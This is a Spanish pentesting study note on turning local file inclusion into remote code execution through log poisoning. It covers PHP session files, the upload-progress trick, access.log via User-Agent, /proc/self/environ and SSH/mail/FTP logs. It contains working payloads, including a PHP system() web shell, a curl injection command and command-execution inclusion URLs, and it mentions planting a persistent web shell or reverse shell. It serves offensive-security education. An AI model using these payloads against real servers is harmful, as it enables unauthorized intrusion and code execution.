---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - File-Inclusion
Descripción: "Hacer que el propio servidor escriba tu código en un fichero que luego incluyes: sesiones, access.log, /proc/self y logs de servicio"
Fecha de actualización: 2026-12-15
Nota previa: "[[08 - LFI + File Upload a RCE]]"
Nota siguiente: "[[10 - De lectura arbitraria a compromiso total]]"
Area: "[[File Inclusion.base|File Inclusion]]"
---

Cuando no podemos [[08 - LFI + File Upload a RCE|subir un fichero]] ni [[07 - Remote File Inclusion (RFI)|incluir uno remoto]], queda una tercera vía a RCE: que sea **el propio servidor** quien escriba nuestro código en un fichero. <mark style="background: #ADCCFFA6;">El log poisoning consiste en inyectar código PHP en un campo que acaba registrado en un fichero (un log, una sesión) y después incluir ese fichero con la LFI para ejecutarlo</mark>. Funciona con cualquier [[00 - Introducción a File Inclusion|sink con capacidad de ejecución]] y solo exige una condición: que la app tenga **permiso de lectura** sobre el fichero envenenado.

# PHP session poisoning

Las apps PHP guardan datos de sesión en ficheros del back-end. El nombre del fichero es el valor de la cookie `PHPSESSID` con el prefijo `sess_`:

- **Linux**: `/var/lib/php/sessions/sess_<PHPSESSID>`
- **Windows**: depende de `session.save_path` (sin ruta universal); en XAMPP suele ser `C:\xampp\tmp\sess_<PHPSESSID>`. Confírmala leyendo `php.ini` o un `phpinfo()`.

El ataque tiene cuatro pasos. Primero, **incluir nuestro propio fichero de sesión** para ver qué datos contiene y cuáles controlamos:

```text
/index.php?language=/var/lib/php/sessions/sess_nhhv8i0o6ua4g88bkdl9u1fdsd
```

Si vemos un valor reflejado de un parámetro nuestro (p. ej. la app guarda `?language=` como `page`), lo confirmamos cambiándolo:

```text
/index.php?language=session_poisoning
```

Al re-incluir el fichero de sesión, debe aparecer `session_poisoning`. Confirmado el control, **envenenamos** con un web shell URL-encodeado:

```text
/index.php?language=%3C%3Fphp%20system%28%24_GET%5B%22cmd%22%5D%29%3B%3F%3E
```

Y por último incluimos la sesión ejecutando comando:

```text
/index.php?language=/var/lib/php/sessions/sess_nhhv8i0o6ua4g88bkdl9u1fdsd&cmd=id
```

> [!warning]+ La sesión se sobrescribe en cada inclusión
> Tras incluir el fichero, el valor `page` se actualiza con la última petición, **borrando** el web shell. Hay que re-envenenar antes de cada ejecución. Lo práctico es usar el primer RCE para <mark style="background: #FF5582A6;">escribir un web shell permanente en el webroot o lanzar una reverse shell</mark>, y dejar de depender de la sesión.

> [!important]+ `PHP_SESSION_UPLOAD_PROGRESS` — y el cambio de default que casi nadie ha visto
> Si la sesión no guarda ningún dato controlable, se puede **forzar** uno. Al enviar un `POST` *multipart* que incluya un campo cuyo nombre sea el valor de `session.upload_progress.name` (por defecto `PHP_SESSION_UPLOAD_PROGRESS`), PHP escribe la información de progreso en el fichero de sesión bajo la clave `upload_progress_` + el valor que hayas enviado en ese campo. Y lo hace pronto: *"The upload progress information is written to the session **before any scripts are executed**"*.
>
> Lo potente es que la propia documentación de PHP nombra este ataque:
>
> > *"file names and field names are not validated and may contain PHP code, making any local file inclusion vulnerability trivial to exploit"*
>
> O sea: el payload no va en el campo de progreso, va en el **nombre de fichero** o el **nombre de campo** del `multipart`, que PHP vuelca crudos en la sesión.
>
> > [!danger]+ Corrección: ya **no** viene activado por defecto
> > Se repite —y esta nota lo afirmaba— que `session.upload_progress.enabled` está `On` de fábrica. <mark style="background: #FF5582A6;">Dejó de ser cierto</mark>. El manual ahora dice:
> >
> > > *"Defaults to `Off` (disabled). Prior to PHP 8.2.36, 8.3.37, 8.4.28, 8.5.13, and 8.6.0, the default value was `On`."*
> >
> > PHP invirtió el default en esas versiones de parche, casi con seguridad por este mismo vector. <mark style="background: #FFB86CA6;">Consecuencia operativa: contra un PHP parcheado al día la técnica solo funciona si el administrador la activó a mano</mark>, y contra cualquier instalación anterior a esos parches sigue funcionando sola. Antes de quemar peticiones, mira la versión exacta en `X-Powered-By` o en un `phpinfo()`.
>
> La ventana es estrecha por diseño: `session.upload_progress.cleanup` viene en `On` y su descripción es *"Cleanup the progress information as soon as all POST data has been read (i.e. upload completed)"*. La forma de mantener el fichero vivo es **no terminar de enviar el `POST`** —mandar las cabeceras y el cuerpo a goteo, incluir la sesión mientras tanto—, o reenviar en bucle mientras se intenta la inclusión. También existe `$_SESSION[$key]["cancel_upload"] = true` para abortar la subida desde dentro.

# Server log poisoning (Apache / Nginx)

El `access.log` registra, entre otras cosas, la cabecera `User-Agent` de cada petición — y esa cabecera la controlamos nosotros. Envenenamos el `User-Agent` con código PHP y luego incluimos el log.

<mark style="background: #FFB8EBA6;">El factor decisivo es el permiso de lectura</mark>, y **depende de la distro y la config**: los logs de **Apache** suelen ser `640 root:adm` (ilegibles para `www-data`); los de **Nginx**, según la instalación, pueden pertenecer al usuario del worker y quedar legibles. No lo des por hecho —prueba a incluir el log; si falla por permisos, cambia de vector—. Rutas por defecto:

| Servicio | Debian / Ubuntu | RHEL / CentOS | Windows (XAMPP) |
| - | - | - | - |
| Apache `access` | `/var/log/apache2/access.log` | `/var/log/httpd/access_log` | `C:\xampp\apache\logs\access.log` |
| Apache `error` | `/var/log/apache2/error.log` | `/var/log/httpd/error_log` | `C:\xampp\apache\logs\error.log` |
| Nginx | `/var/log/nginx/access.log` | `/var/log/nginx/access.log` | `C:\nginx\log\access.log` |

Si la ruta no es la estándar, se [[11 - Detección y fuzzing automatizado|fuzzea con una wordlist LFI]], o se lee la config del servidor (`/etc/apache2/apache2.conf` → variable `APACHE_LOG_DIR` en `/etc/apache2/envvars`) para localizarla.

Primero confirmamos que podemos leer el log:

```text
/index.php?language=/var/log/apache2/access.log
```

Después envenenamos el `User-Agent`. Con `curl` es directo (un fichero de cabecera evita problemas de escaping del shell):

```shell-session
$ echo -n 'User-Agent: <?php system($_GET["cmd"]); ?>' > Poison
$ curl -s "http://target/index.php" -H @Poison
```

Y se incluye el log pasando el comando:

```text
/index.php?language=/var/log/apache2/access.log&cmd=id
```

> [!warning]+ Los logs pesan — cuidado en producción
> Un `access.log` real puede ocupar cientos de MB. Incluirlo por LFI puede tardar mucho o, en el peor caso, tumbar el servidor. <mark style="background: #FFB86CA6;">En un objetivo en producción, sé quirúrgico</mark>: no lances peticiones innecesarias. Cualquier petición se loguea, así que puedes envenenar desde una petición distinta a la de la LFI.

# `/proc/self/` como alternativa sin acceso a logs

Si no tenemos lectura sobre los logs, el pseudo-sistema `/proc` ofrece vías equivalentes:

- **`/proc/self/environ`**: contiene las variables de entorno del proceso, incluida `HTTP_USER_AGENT`. Se envenena igual que un log: inyectar PHP en el `User-Agent` e incluir `environ`.
- **`/proc/self/fd/N`**: los descriptores de fichero abiertos por el proceso PHP. Haciendo *bruteforce* de `N` (típicamente `0`–`50`) podemos toparnos con el handle de un log al que no llegábamos por su ruta.
- **`/proc/self/cmdline`**: revela la línea de comandos del proceso — útil para descubrir rutas absolutas.

```text
/index.php?language=../../../../proc/self/environ&cmd=id
```

Estos ficheros también suelen requerir privilegios, así que no siempre están disponibles.

# Otros logs de servicio

Cualquier log que registre un valor que controlamos **y** podamos leer es candidato. Los clásicos:

- **`/var/log/auth.log`** (Debian/Ubuntu) o **`/var/log/secure`** (RHEL/CentOS): si SSH está expuesto, intentar loguear con un **username** que sea código PHP — queda registrado en el log de autenticación.
- **`/var/log/mail`** o `/var/mail/<user>`: enviar un correo con el cuerpo/asunto envenenado.
- **`/var/log/vsftpd.log`**: loguear en FTP con username malicioso.

La metodología es general: localizar un log legible que registre una entrada nuestra, envenenarla, e incluir el log.

# Gotchas de stacks modernos

- <mark style="background: #8000E1A6;">**Logging estructurado mata esta técnica**</mark>: si la app loguea a `journald` (binario, no incluible como PHP), a syslog remoto, o a un sink cloud (CloudWatch, ELK, Loki) en vez de a ficheros planos, no hay fichero de texto que envenenar e incluir. Cada vez más común — verifica el destino real de los logs antes de invertir tiempo.
- **Hardening de permisos**: distros modernas restringen la lectura de logs; `SELinux`/`AppArmor` pueden impedir que `www-data` lea `/var/log` aunque los permisos POSIX lo permitan.
- **Sanitización de logs**: algunos servidores escapan caracteres de control en el `User-Agent`, rompiendo el payload.

> [!info]+ Fuentes
> - [HackTricks — LFI2RCE via logs / sessions](https://book.hacktricks.xyz/pentesting-web/file-inclusion) · [PayloadsAllTheThings — File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
> - [PHP — `session.upload_progress`](https://www.php.net/manual/en/session.upload-progress.php) y [Session configuration](https://www.php.net/manual/en/session.configuration.php) (el cambio de default y el aviso de seguridad, citados arriba)

Con todas las vías de explotación cubiertas, toca la fase de **encontrar y confirmar** la vulnerabilidad —incluyendo la LFI a ciegas— y automatizar el proceso: [[11 - Detección y fuzzing automatizado]].
